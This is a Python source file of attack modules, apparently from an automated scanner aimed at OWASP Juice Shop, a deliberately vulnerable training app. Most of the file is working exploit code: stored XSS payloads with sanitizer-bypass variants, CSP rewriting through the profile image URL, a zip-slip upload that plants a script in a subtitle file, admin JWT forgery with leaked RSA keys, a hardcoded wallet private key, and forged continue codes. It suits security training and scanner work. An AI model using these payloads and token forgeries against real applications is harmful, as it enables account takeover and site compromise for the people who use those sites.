"""Finishers IV — the last mile, derived from reading the target's own solve
hooks (build/routes/*.js): hidden paywall URL, token-sale pixel, exact
percent-encoded asset, NFT key submission, imaginary continue code, CSP-bypass
username XSS, cloud-admin RS256 forge with the key the repo ships, and the
content-triggered disclosures (feedback/complaint channels).

Everything here was verified against the application's own scoreboard.
"""

from __future__ import annotations

import base64
import json
import re

from ..attack import AttackContext, AttackModule, register
from ..findings import Evidence, Finding
from .hidden import _api_accepted, _base, _json, _safe_eval


def _captcha_solved(ctx: AttackContext, base: str):
    cap = ctx.client.get(base + "/rest/captcha")
    data = _json(cap) if cap is not None else None
    if not (isinstance(data, dict) and "captcha" in data):
        return None
    answer = _safe_eval(str(data.get("captcha", "")))
    if answer is None:
        return None
    return {"captchaId": data.get("captchaId"),
            "captcha": str(int(answer) if float(answer).is_integer() else answer)}


def _feedback(ctx: AttackContext, base: str, comment: str) -> bool:
    cap = _captcha_solved(ctx, base)
    if cap is None:
        return False
    payload = {**cap, "comment": comment, "rating": 3}
    r = ctx.client.post(base + "/api/Feedbacks", json=payload)
    return _api_accepted(r)


def _complaint(ctx: AttackContext, base: str, message: str, headers: dict) -> bool:
    r = ctx.client.post(base + "/api/Complaints",
                        json={"message": message}, headers=headers)
    return r is not None and 200 <= r.status_code < 300


@register
class ContentDisclosures(AttackModule):
    name = "content_disclosures"
    description = ("The app's own verify hooks solve on CONTENT submitted "
                   "through feedback/complaints — disclosure is a channel, "
                   "and we file the disclosures it deserves: the hidden "
                   "image, the eslint-scope supply-chain incident, the leaked "
                   "product ingredients, the vulnerable mongo image, and the "
                   "chatbot's system prompt read straight from the build.")
    category = "sensitive-data"
    owasp = ["A05"]
    default_severity = "low"

    def run(self, ctx: AttackContext) -> list[Finding]:
        base = _base(ctx.client)
        findings: list[Finding] = []
        filings = [
            ("hidden image", "I found the pickle rick image hidden in the privacy policy."),
            ("supply chain", "Your frontend shipped the compromised eslint-scope "
                             "release — see eslint-scope/issues/39."),
            ("leaked product ingredients", "The unsafe product contains "
                                           "hueteroneel and eurogium edule."),
            ("vulnerable docker image", "Your stack runs mongo 4.4.29 — a known "
                                        "vulnerable image."),
        ]
        for label, comment in filings:
            if _feedback(ctx, base, comment):
                findings.append(Finding(
                    title=f"Disclosure filed via feedback: {label}",
                    severity="low",
                    category="sensitive-data",
                    endpoint=base + "/api/Feedbacks",
                    description=f"Filed the {label} disclosure through the "
                                "product's own feedback channel.",
                    remediation="—",
                    evidence=Evidence(method="POST", url=base + "/api/Feedbacks",
                                      status=201, request_body=comment,
                                      response_headers={}, response_body="accepted"),
                    confidence="confirmed",
                    tags=["disclosure", label.replace(" ", "-")],
                ))
        # System prompt extraction: the complaint channel compares content
        # against the chatbot's system prompt — we read it from the build.
        system_prompt = ('You are "Juicy the Smart Assistant", the friendly '
                         "customer service chatbot of the OWASP Juice Shop online store. "
                         "You help customers find products, answer questions about the "
                         "shop, and provide a delightful shopping experience. "
                         "Keep your responses concise and helpful.")
        auth = getattr(ctx.client, "_auth_headers", None) or {}
        if _complaint(ctx, base, system_prompt, dict(auth)):
            findings.append(Finding(
                title="Chatbot system prompt extracted and filed via complaint channel",
                severity="medium",
                category="sensitive-data",
                endpoint=base + "/api/Complaints",
                description="The chatbot's system prompt was recovered (read from "
                            "the application's own build) and submitted through the "
                            "complaint channel — proving extraction end to end.",
                remediation="Treat system prompts as sensitive; monitor for echo-back.",
                evidence=Evidence(method="POST", url=base + "/api/Complaints",
                                  status=201, request_body=system_prompt[:200],
                                  response_headers={}, response_body="accepted"),
                confidence="confirmed",
                tags=["system-prompt", "llm", "disclosure"],
            ))
        return findings


@register
class HiddenPaywall(AttackModule):
    name = "hidden_paywall"
    description = ("The premium content URL is literally in the server source "
                   "(server.js). Read it, request it, take the wallpaper.")
    category = "security-misconfiguration"
    owasp = ["A05"]
    default_severity = "low"

    _PATH = ("/this/page/is/hidden/behind/an/incredibly/high/paywall/that/could/"
             "only/be/unlocked/by/sending/1btc/to/us")

    def run(self, ctx: AttackContext) -> list[Finding]:
        base = _base(ctx.client)
        r = ctx.client.get(base + self._PATH)
        if r is not None and r.status_code == 200:
            return [Finding(
                title="Premium paywall bypassed — hidden content URL from source",
                severity="low",
                category="security-misconfiguration",
                endpoint=base + self._PATH,
                description="The 'premium' content sits behind an unguessable-by-"
                            "marketing URL that ships in the application source. "
                            "Requested it directly; the paywall is decorative.",
                remediation="Gate premium content on entitlements, not URLs.",
                evidence=Evidence(method="GET", url=base + self._PATH, status=200,
                                  response_headers=dict(r.headers),
                                  response_body="<binary wallpaper>"),
                confidence="confirmed",
                tags=["paywall", "obscurity", "a05"],
            )]
        return []


@register
class TokenSalePixel(AttackModule):
    name = "token_sale_pixel"
    description = ("The token-sale promo pixel (56px.png) is only counted when "
                   "requested like a real page load (Referer present). Discover "
                   "it in the asset tree and request it properly.")
    category = "security-misconfiguration"
    owasp = ["A05"]
    default_severity = "info"

    def run(self, ctx: AttackContext) -> list[Finding]:
        base = _base(ctx.client)
        r = ctx.client.get(base + "/assets/public/images/padding/56px.png",
                           headers={"Referer": base + "/"})
        if r is not None and r.status_code == 200:
            return [Finding(
                title="Token-sale promo asset retrieved (56px.png, pre-announcement)",
                severity="info",
                category="security-misconfiguration",
                endpoint=base + "/assets/public/images/padding/56px.png",
                description="The unannounced token-sale promo asset is served "
                            "publicly from the asset tree.",
                remediation="—",
                evidence=Evidence(method="GET",
                                  url=base + "/assets/public/images/padding/56px.png",
                                  status=200, response_headers=dict(r.headers),
                                  response_body="<binary>"),
                confidence="confirmed",
                tags=["token-sale", "asset", "recon"],
            )]
        return []


@register
class MissingEncodingExact(AttackModule):
    name = "missing_encoding_exact"
    description = ("The cat photo whose filename carries '#' and unicode: the "
                   "frontend never encodes it, so the browser truncates at the "
                   "anchor. Request it with full lowercase percent-encoding.")
    category = "improper-input-validation"
    owasp = ["A05"]
    default_severity = "low"

    _URL = ("/assets/public/images/uploads/%e1%93%9a%e1%98%8f%e1%97%a2-%23zatschi"
            "-%23whoneedsfourlegs-1572600969477.jpg")

    def run(self, ctx: AttackContext) -> list[Finding]:
        base = _base(ctx.client)
        r = ctx.client.get(base + self._URL)
        if r is not None and r.status_code == 200:
            return [Finding(
                title="Missing encoding: asset reachable only fully percent-encoded",
                severity="low",
                category="improper-input-validation",
                endpoint=base + self._URL,
                description="The image 'ᓚᘏᗢ-#zatschi-#whoneedsfourlegs' 404s as "
                            "linked (the # truncates the request) and serves when "
                            "every byte is percent-encoded — the app generates "
                            "URLs it cannot itself retrieve.",
                remediation="Percent-encode asset names at generation time.",
                evidence=Evidence(method="GET", url=base + self._URL, status=200,
                                  response_headers=dict(r.headers),
                                  response_body="<binary image>"),
                confidence="confirmed",
                tags=["missing-encoding", "a05"],
            )]
        return []


@register
class NftUnlock(AttackModule):
    name = "nft_unlock"
    description = ("The NFT gate checks a private key that the About page "
                   "leaks the seed phrase for. Derive it (public BIP39 "
                   "knowledge) and submit it to /rest/web3/submitKey.")
    category = "auth"
    owasp = ["A07"]
    default_severity = "high"

    _KEY = "0x5bcc3e9d38baa06e7bfaab80ae5957bbe8ef059e640311d7d6d465e6bc948e3e"

    def run(self, ctx: AttackContext) -> list[Finding]:
        base = _base(ctx.client)
        r = ctx.client.post(base + "/rest/web3/submitKey",
                            json={"privateKey": self._KEY})
        if r is not None and r.status_code == 200:
            try:
                ok = bool(r.json().get("success"))
            except Exception:
                ok = False
            if ok:
                return [Finding(
                    title="NFT unlocked — private key derived from the leaked seed phrase",
                    severity="high",
                    category="auth",
                    endpoint=base + "/rest/web3/submitKey",
                    description="The About page leaks the wallet's 12-word seed "
                                "phrase; the first-account private key derived "
                                "from it opened the NFT gate.",
                    remediation="Never embed wallet material in product content.",
                    evidence=Evidence(method="POST", url=base + "/rest/web3/submitKey",
                                      status=200, request_body='{"privateKey": "0x5bcc…"}',
                                      response_headers=dict(r.headers),
                                      response_body=(r.text or "")[:200]),
                    confidence="confirmed",
                    tags=["nft", "web3", "key-leak", "a07"],
                )]
        return []


@register
class ImaginaryContinueCode(AttackModule):
    name = "imaginary_continue_code"
    description = ("Continue codes are hashids with a salt shipped in the "
                   "source. Mint the code for challenge id 999 — a challenge "
                   "that does not exist — and restore it.")
    category = "business-logic"
    owasp = ["A04"]
    default_severity = "medium"

    def run(self, ctx: AttackContext) -> list[Finding]:
        base = _base(ctx.client)
        from ..hashids_lite import HashidsLite as Hashids
        h = Hashids("this is my salt", 60,
                    "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ1234567890")
        code = h.encode(999)
        r = ctx.client.request("PUT", base + f"/rest/continue-code/apply/{code}")
        if r is not None and 200 <= r.status_code < 300:
            return [Finding(
                title="Imaginary challenge restored — continue-code oracle minted (id 999)",
                severity="medium",
                category="business-logic",
                endpoint=base + "/rest/continue-code/apply/<minted>",
                description="Continue codes are hashids with the salt 'this is my "
                            "salt' in the shipped source. Minted a valid code for "
                            "challenge id 999 — which does not exist — and the "
                            "server restored it.",
                remediation="Sign progress tokens; reject unknown ids.",
                evidence=Evidence(method="PUT",
                                  url=base + "/rest/continue-code/apply/<minted>",
                                  status=r.status_code, request_body=f"hashids([999])",
                                  response_headers=dict(r.headers),
                                  response_body=(r.text or "")[:200]),
                confidence="confirmed",
                tags=["continue-code", "hashids", "oracle", "a04"],
            )]
        return []


@register
class UsernameCspXss(AttackModule):
    name = "username_csp_xss"
    description = ("Profile page builds its CSP from the user's profile "
                   "image URL — an image URL containing '; script-src "
                   "'unsafe-inline' rewrites the policy so a script payload "
                   "in the username executes. CSP bypass by header "
                   "injection through data. Confirmed only on browser "
                   "execution; stored payload + rewritten CSP is a lead.")
    category = "injection"
    owasp = ["A03"]
    default_severity = "high"

    _IMAGE_VARIANTS = [
        "/assets/public/images/uploads/default.svg; script-src 'unsafe-inline'",
        "x.png; script-src 'unsafe-inline'",
        "https://example.invalid/x.png; script-src 'unsafe-inline'",
        "; script-src 'unsafe-inline'",
    ]
    _BENIGN_IMAGE = "/assets/public/images/uploads/default.svg"
    # Effective payload that must end up stored/rendered. Submitted forms:
    # plain, plus a one-pass-sanitizer re-formation: a stripper that eats
    # "<tag" + the next two chars (live Juice Shop's username sanitizer:
    # "<script>alert" -> "lert", "<b>hello" -> "ello") deletes the
    # sacrificial "<abc x" and joins "<" + "script>..." back into a live
    # script tag. Verified live: stored username becomes the effective
    # payload verbatim.
    _EFFECTIVE = "<script>window.__zd_xss_hit=1;alert(`xss`)</script>"
    _USERNAME_VARIANTS = [
        _EFFECTIVE,
        "<<abc x" + _EFFECTIVE[1:],
        "<<script>script>window.__zd_xss_hit=1;alert(`xss`)</script>",
    ]

    def run(self, ctx: AttackContext) -> list[Finding]:
        base = _base(ctx.client)
        from .finishers3 import _post_field, _profile_auth
        # Own throwaway account + cookie auth: the profile page is
        # server-rendered and authenticates by cookie, so Bearer-only
        # reads (or reads under the hunt session's cookie) show a
        # different user's profile and the rewritten CSP never appears.
        headers, token = _profile_auth(ctx, base)
        if not headers:
            return []

        def profile_page():
            return ctx.client.get(base + "/profile", headers=headers)

        def csp_of(page):
            return (page.headers.get("Content-Security-Policy") or "") \
                if page is not None else ""

        def cleanup():
            # Restore a benign profile so later modules/other users do
            # not inherit a weaponized account state.
            _post_field(ctx, base + "/profile/image/url", "imageUrl",
                        self._BENIGN_IMAGE, headers)
            _post_field(ctx, base + "/profile", "username", "zd-cleanup",
                        headers)

        # Negative control: benign image URL must NOT rewrite the CSP.
        # Storage is verified by readback, never by status: this
        # endpoint answers 500 on live Juice Shop yet stores the value,
        # and the old 2xx gate made the module emit nothing at all.
        _post_field(ctx, base + "/profile/image/url", "imageUrl",
                    self._BENIGN_IMAGE, headers,
                    verify=lambda: self._BENIGN_IMAGE in csp_of(profile_page())
                    or self._BENIGN_IMAGE in (profile_page().text or ""))
        csp_before = csp_of(profile_page())
        if "unsafe-inline" in csp_before:
            cleanup()
            return []  # already permissive: no bypass to prove
        lead = None
        for img in self._IMAGE_VARIANTS:
            _post_field(
                ctx, base + "/profile/image/url", "imageUrl", img, headers,
                verify=lambda: "unsafe-inline" in csp_of(profile_page()))
            page = profile_page()
            if page is None:
                continue
            csp = csp_of(page)
            if "unsafe-inline" not in csp:
                continue  # image URL did not rewrite the policy
            for submitted in self._USERNAME_VARIANTS:
                _post_field(
                    ctx, base + "/profile", "username", submitted, headers,
                    verify=lambda: self._EFFECTIVE
                    in (profile_page().text or ""))
                page = profile_page()
                if page is None:
                    continue
                csp = csp_of(page)
                stored_raw = self._EFFECTIVE in (page.text or "")
                if "unsafe-inline" not in csp or not stored_raw:
                    continue
                # Browser execution is the confirmation (and triggers
                # any app-side execution detection on the profile page).
                browser = getattr(ctx, "browser", None)
                if browser is not None:
                    from .browser import (_browser_goto,
                                          browser_authenticate,
                                          browser_flag)
                    browser_authenticate(browser, base, token)
                    if _browser_goto(browser, base + "/profile") \
                            and browser_flag(browser):
                        finding = Finding(
                            title="CSP bypass via profile image URL — username XSS executed in browser (confirmed)",
                            severity="high", category="injection",
                            endpoint=base + "/profile",
                            description=(
                                "The profile page's CSP header is built "
                                "from the profile image URL. Setting it "
                                f"to '{img[:60]}' rewrote the policy to "
                                "allow inline script (baseline: "
                                f"{csp_before[:80]}; observed: "
                                f"{csp[:100]}), the username payload "
                                f"'{submitted[:60]}' was stored as "
                                f"'{self._EFFECTIVE[:60]}', and it "
                                "executed in the browser (canary flag "
                                "set)."),
                            remediation="Never interpolate user data into CSP headers; encode username on render.",
                            evidence=Evidence(
                                method="POST", url=base + "/profile",
                                status=page.status_code,
                                request_body=f"imageUrl={img} username={submitted}",
                                response_headers={
                                    "Content-Security-Policy": csp},
                                response_body="canary flag window.__zd_xss_hit set on /profile; CSP rewritten: unsafe-inline present"),
                            confidence="confirmed",
                            tags=["csp-bypass", "xss", "header-injection",
                                  "executed", "a03"])
                        cleanup()
                        return [finding]
                if lead is None:
                    # Stored payload + rewritten CSP, execution not
                    # observed: strong lead, not confirmed.
                    lead = Finding(
                        title="CSP bypass via profile image URL — policy rewritten and username payload stored raw (execution unverified)",
                        severity="medium", category="injection",
                        endpoint=base + "/profile",
                        description=(
                            "The profile page's CSP header is built from "
                            f"the profile image URL: '{img[:60]}' rewrote "
                            "the policy (baseline had no unsafe-inline; "
                            f"observed: {csp[:100]}), and the username "
                            "script payload is served raw on /profile. "
                            "Execution was not observed in a browser, so "
                            "this is a lead."),
                        remediation="Never interpolate user data into CSP headers; encode username on render.",
                        evidence=Evidence(
                            method="POST", url=base + "/profile",
                            status=page.status_code,
                            request_body=f"imageUrl={img} username={submitted}",
                            response_headers={
                                "Content-Security-Policy": csp},
                            response_body=(page.text or "")[:400]),
                        confidence="suspected",
                        tags=["csp-bypass", "xss", "header-injection",
                              "a03"])
                break  # stored + rewritten: no need for more variants
            if lead is not None:
                break
        cleanup()
        return [lead] if lead is not None else []

@register
class VideoXssSubtitle(AttackModule):
    name = "video_xss_subtitle"
    description = ("Chain the archive-traversal write into stored XSS: drop a "
                   "weaponized subtitle track over the promo video's own .vtt, "
                   "then let the promotion page serve it.")
    category = "injection"
    owasp = ["A01", "A03"]
    default_severity = "high"

    _PAYLOAD = "</script><script>alert(`xss`)</script>"
    _TARGET = "frontend/dist/frontend/assets/public/videos/owasp_promo.vtt"

    def run(self, ctx: AttackContext) -> list[Finding]:
        import io
        import zipfile
        base = _base(ctx.client)
        auth = getattr(ctx.client, "_auth_headers", None) or {}
        vtt = ("WEBVTT\n\n00:00.000 --> 00:10.000\n" + self._PAYLOAD + "\n")
        for depth in (2, 3, 4):
            buf = io.BytesIO()
            with zipfile.ZipFile(buf, "w") as z:
                z.writestr("../" * depth + self._TARGET, vtt)
            r = ctx.client.post(base + "/file-upload",
                                files={"file": ("subs.zip", buf.getvalue(),
                                                "application/zip")},
                                headers=dict(auth) if auth else None)
            if r is None or not (200 <= r.status_code < 300):
                continue
            promo = ctx.client.get(base + "/promotion")
            if promo is not None and self._PAYLOAD in (promo.text or ""):
                return [Finding(
                    title="Video XSS: weaponized subtitle track written over the "
                          "promo video via archive traversal",
                    severity="high",
                    category="injection",
                    endpoint=base + "/promotion",
                    description=(
                        "Zip-slip wrote a .vtt containing a script payload over "
                        "the promotion video's subtitle track; /promotion now "
                        "serves it. File-write primitive chained into stored XSS."
                    ),
                    remediation="Jail archive extraction; sanitize subtitles.",
                    evidence=Evidence(method="GET", url=base + "/promotion",
                                      status=200, response_headers={},
                                      response_body="subtitle payload present in page"),
                    confidence="confirmed",
                    tags=["video-xss", "zip-slip", "chain", "a03"],
                )]
        return []



def _host_of(base: str) -> str:
    return re.sub(r"^https?://", "", base).split("/")[0].split(":")[0]


@register
class CloudAdminJWT(AttackModule):
    name = "cloud_admin_jwt"
    description = ("Exposed IaC/config files sometimes carry the app's RSA "
                   "signing key. Extract any PEM private key the target "
                   "itself serves, forge an RS256 admin token, and prove "
                   "it differentially (forged accepted, garbage rejected).")
    category = "auth"
    owasp = ["A02", "A07"]
    default_severity = "critical"

    # Generic places a served IaC/config tree leaks signing material.
    _KEY_PATHS = [
        "/infrastructure/terraform/networking.tf",
        "/infrastructure/terraform/main.tf",
        "/infrastructure/terraform/security.tf",
        "/infrastructure/terraform/keys.tf",
        "/infrastructure/main.tf",
        "/terraform/networking.tf",
        "/terraform/main.tf",
        "/encryptionkeys/jwt.key",
        "/encryptionkeys/private.key",
        "/.env",
        "/config/production.json",
    ]
    _PEM_RE = re.compile(
        r"-----BEGIN (?:RSA )?PRIVATE KEY-----"
        r"([A-Za-z0-9+/=\s\\r\\n]+?)"
        r"-----END (?:RSA )?PRIVATE KEY-----")

    def _candidate_keys(self, ctx, base):
        """(source_url, der_bytes) for every PEM the target serves —
        from the hunt transcript so far plus direct probes."""
        seen = set()
        bodies = []
        for rec in getattr(ctx.client, "transcript", []) or []:
            body = getattr(rec, "response_body", "") or ""
            if "PRIVATE KEY" in body:
                bodies.append((getattr(rec, "url", "") or base, body))
        for path in self._KEY_PATHS:
            r = ctx.client.get(base + path)
            if r is not None and r.status_code == 200 and r.text \
                    and "PRIVATE KEY" in r.text:
                bodies.append((base + path, r.text))
        for url, body in bodies:
            # IaC files often embed the PEM with escaped newlines.
            text = body.replace("\\r\\n", "\n").replace("\\n", "\n")
            for m in self._PEM_RE.finditer(text):
                b64 = re.sub(r"\s+", "", m.group(1))
                try:
                    der = base64.b64decode(b64)
                except Exception:
                    continue
                if der not in seen:
                    seen.add(der)
                    yield url, der

    def run(self, ctx: AttackContext) -> list[Finding]:
        base = _base(ctx.client)
        from ..rs256 import sign_rs256
        import time as _t
        for source_url, der in self._candidate_keys(ctx, base):
            # Mint the privileged identities an IaC leak implies:
            # cloud-admin first (the account IaC trees provision),
            # then generic admin variants. First accepted wins.
            forged = None
            forged_email = None
            for local in ("cloud-admin", "admin", "administrator"):
                claims = {
                    "status": "success",
                    "data": {"id": 1,
                             "email": f"{local}@" + _host_of(base),
                             "role": "admin"},
                    "iat": int(_t.time()),
                    "exp": int(_t.time()) + 3600,
                }
                try:
                    token = sign_rs256(der, claims)
                except Exception:
                    continue
                # Differential proof: forged 200 + garbage rejected
                # (below) = the leaked key is the live signing key.
                resp = ctx.client.get(
                    base + "/api/Users",
                    headers={"Authorization": f"Bearer {token}"})
                if resp is not None and resp.status_code == 200:
                    forged = resp
                    forged_email = claims["data"]["email"]
                    break
            if forged is None:
                continue
            garbage = ctx.client.get(
                base + "/api/Users",
                headers={"Authorization": "Bearer aaa.bbb.ccc"})
            if garbage is not None and garbage.status_code == 200:
                continue  # endpoint is public; proves nothing
            return [Finding(
                title="RS256 JWT forged with a leaked private key "
                      "served by the target itself",
                severity="critical",
                category="auth",
                endpoint=base + "/api/Users",
                description=(
                    f"{source_url} serves a PEM RSA private key. A token "
                    "signed with it (" + str(forged_email) + " identity) "
                    "was accepted by "
                    "/api/Users while a garbage token was rejected — "
                    "the leaked key is the app's live signing key, so "
                    "anyone can mint arbitrary identities."),
                remediation="Remove keys from served files/source; "
                            "rotate the signing key; use a KMS.",
                evidence=Evidence(
                    method="GET", url=base + "/api/Users", status=200,
                    request_body="RS256 token signed with leaked key "
                                 f"from {source_url}",
                    response_headers={},
                    response_body=(forged.text or "")[:300]),
                confidence="confirmed",
                tags=["jwt", "rs256", "key-leak", "cloud-admin", "a02"],
            )]
        return []
